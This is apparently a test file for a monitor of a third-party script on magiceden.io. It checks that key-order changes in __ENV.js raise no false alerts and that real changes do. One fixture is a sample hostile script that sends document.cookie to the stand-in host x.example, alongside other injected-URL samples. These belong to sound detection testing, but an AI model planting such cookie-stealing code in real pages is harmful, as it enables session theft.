// magiceden.io false alarm (2026-12-26 16:40 UTC): https://magiceden.us/__ENV.js is a 215-byte runtime config served by
// several origin instances that write the same JSON with keys in a different order. Its raw hash flipped between 3
// values and fired "Third-party script content changed". The fixtures are the three real variants.
import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { createHash } from "node:crypto";
import { join } from "node:path";
import { loadWorker, memKV, fakeNet, ROOT } from "./load.mjs";

const FX = join(ROOT, "test", "fixtures");
const V = ["magiceden-env-bc9c4c49a7d2.js", "magiceden-env-1f3df5356eca.js", "magiceden-env-3ff0d3b446e3.js"].map(f => readFileSync(join(FX, f), "utf8"));
const sha = s => createHash("sha256").update(s).digest("hex");
const ENV = (KV) => ({ KV, TG_TOKEN: "test-token", WEBHOOK_SECRET: "test-secret", ADMIN_CHAT_ID: "1" });
const T0 = Date.UTC(2026, 11, 26, 16, 40), RUN = 5 * 60 * 1000;
const D = "magiceden.io", SRC = "https://magiceden.us/__ENV.js";
// registry lookups answer "no data" at once so each cron run takes ~0.1 s instead of ~5 s of retries
const FAST = { "https://data.iana.org/rdap/dns.json": { body: JSON.stringify({ services: [] }), headers: { "content-type": "application/json" } }, [`https://www.whois.com/whois/${D}`]: { status: 404, body: "" } };
const HOME = `<html><head><script src="${SRC}"></script></head><body>ok</body></html>`;

function tgLog() { const sent = []; return { sent, telegram: async (url, init) => { sent.push(JSON.parse(init.body)); return new Response(JSON.stringify({ ok: true, result: {} }), { headers: { "content-type": "application/json" } }); } }; }
const seed = (tpHash, extra = {}) => memKV({ doms: [D], [`dom:${D}`]: { chats: [1], snap: { d: D, site: D, zone: D, at: 1, ok: { ns: true, web: true }, ns: ["ada.ns.cloudflare.com"], tpHosts: ["magiceden.us"], tp: { [SRC]: tpHash }, drainer: [], ...extra } } });
async function run(W, KV, t, body, i) {
  const log = [];
  globalThis.fetch = fakeNet({ ns: { [D]: ["ada.ns.cloudflare.com."] }, pages: { [`https://${D}/`]: HOME, [SRC]: { body, headers: { "content-type": "application/javascript" } }, ...FAST }, log, telegram: t.telegram });
  const r = await W.__t.cron(ENV(KV), T0 + i * RUN);
  assert.equal(log.filter(u => u === SRC).length, 1, "one fetch of the script per run (no extra subrequests)");
  assert.ok(r.subreq < 50, `subrequests ${r.subreq}`);
  return r;
}

test("fixtures: the three __ENV.js variants differ only in key order (same bytes, same keys and values)", () => {
  assert.equal(new Set(V.map(sha)).size, 3);
  assert.ok(V.every(v => v.length === 215));
  const obj = v => JSON.parse(v.slice(v.indexOf("=") + 1).trim().replace(/;$/, ""));
  for (const v of V) assert.deepEqual(obj(v), obj(V[0]));
});

test("tpHash: __ENV.js served in 3 key orders never alerts (stored hash = live raw hash of the bc9c variant)", async () => {
  const W = await loadWorker("frontwarden-monitor"); const KV = seed(sha(V[0])); const t = tgLog();
  for (const [i, body] of [V[1], V[2], V[0], V[2], V[1]].entries()) {
    const r = await run(W, KV, t, body, i);
    assert.deepEqual(r.alerts, [], `run ${i}`);
  }
  assert.equal(t.sent.length, 0, "no Telegram message");
  assert.equal([...KV.m.keys()].filter(k => k.startsWith("ev:")).length, 0, "no evidence for a non-change");
});

test("tpHash: a security-relevant value change in __ENV.js (a value that now points at an outside URL) still alerts, with old -> new hash and KV evidence (30-day TTL)", async () => {
  const W = await loadWorker("frontwarden-monitor"); const KV = seed(sha(V[0])); const t = tgLog();
  await run(W, KV, t, V[1], 0); // first run after deploy: re-baselines the canonical hash silently
  // since 2026-12-29 plain value changes (commit SHA, fee, flags) are ordinary (see tp-quiet.test.mjs); a URL origin is not
  const evil = V[2].replace('"NEXT_PUBLIC_TENSOR_TAKER_FEE_BP":"150"', '"NEXT_PUBLIC_TENSOR_TAKER_FEE_BP":"https://x.example/"');
  const r = await run(W, KV, t, evil, 1);
  assert.deepEqual(r.alerts, ["tpHash"]);
  assert.equal(t.sent.length, 1);
  const before = JSON.parse(KV.m.get(`dom:${D}`)); // written after the alert run
  const ek = [...KV.m.keys()].filter(k => k.startsWith(`ev:${D}:`)); assert.equal(ek.length, 1);
  const put = KV.puts.find(p => p.k === ek[0]); assert.equal(put.opts.expirationTtl, 30 * 86400);
  const ev = JSON.parse(put.v); const s = ev.scripts[0];
  assert.equal(s.url, SRC); assert.equal(s.newSize, evil.length); assert.equal(s.head, evil);
  assert.notEqual(s.old, s.new); assert.ok(before.snap.tpSeen[SRC].includes(s.new));
  assert.ok(t.sent[0].text.includes(`${s.old.slice(0, 16)} → ${s.new.slice(0, 16)}`), t.sent[0].text);
  assert.match(t.sent[0].text, /Third-party script content changed/);
  assert.ok(t.sent[0].text.includes(ek[0]));
});

test("tpHash: a code script flapping between two versions alerts once, then stays quiet; a third version alerts", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog();
  const A = "!function(){window.vendor=1}();", B = "!function(){window.vendor=2}();", C = "!function(){fetch('https://x.example/'+document.cookie)}();";
  const KV = seed(sha(A));
  const seq = [[B, ["tpHash"]], [A, []], [B, []], [A, []], [C, ["tpHash"]]];
  for (const [i, [body, want]] of seq.entries()) assert.deepEqual((await run(W, KV, t, body, i)).alerts, want, `run ${i}`);
  assert.equal(t.sent.length, 2);
  const snap = JSON.parse(KV.m.get(`dom:${D}`)).snap;
  assert.deepEqual(snap.tpSeen[SRC], [sha(B), sha(A), sha(C)], "most recently seen last");
});

test("tpHash: tpSeen keeps only the last 5 hashes; a hash that fell out alerts again", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog();
  const v = i => `!function(){window.v=${i}}();`;
  const KV = seed(sha(v(0)));
  for (let i = 1; i <= 5; i++) assert.deepEqual((await run(W, KV, t, v(i), i)).alerts, ["tpHash"]);
  assert.equal(JSON.parse(KV.m.get(`dom:${D}`)).snap.tpSeen[SRC].length, 5);
  assert.deepEqual((await run(W, KV, t, v(0), 6)).alerts, ["tpHash"], "v0 is 6 versions back");
  assert.deepEqual((await run(W, KV, t, v(3), 7)).alerts, [], "v3 is still in the last 5");
});

test("canonical hashing only for pure-JSON data configs under 64 KB: code after the object or >= 64 KB is hashed raw", async () => {
  const W = await loadWorker("frontwarden-monitor"); const t = tgLog();
  // key-order change + trailing code: not pure JSON, must alert
  const KV = seed(sha(V[0]));
  await run(W, KV, t, V[0], 0);
  const withCode = V[1] + "fetch('https://x.example/');";
  assert.deepEqual((await run(W, KV, t, withCode, 1)).alerts, ["tpHash"]);
  // a big config (>= 64 KB since 2026-12-29, was 4 KB) with only the key order changed: hashed raw, so it alerts
  const big = (o) => "window.__ENV = " + JSON.stringify(o) + ";";
  const o1 = { a: "x".repeat(66000), b: "1" }, o2 = { b: "1", a: "x".repeat(66000) };
  const KV2 = seed(sha(big(o1)));
  assert.deepEqual((await run(W, KV2, t, big(o2), 2)).alerts, ["tpHash"]);
});
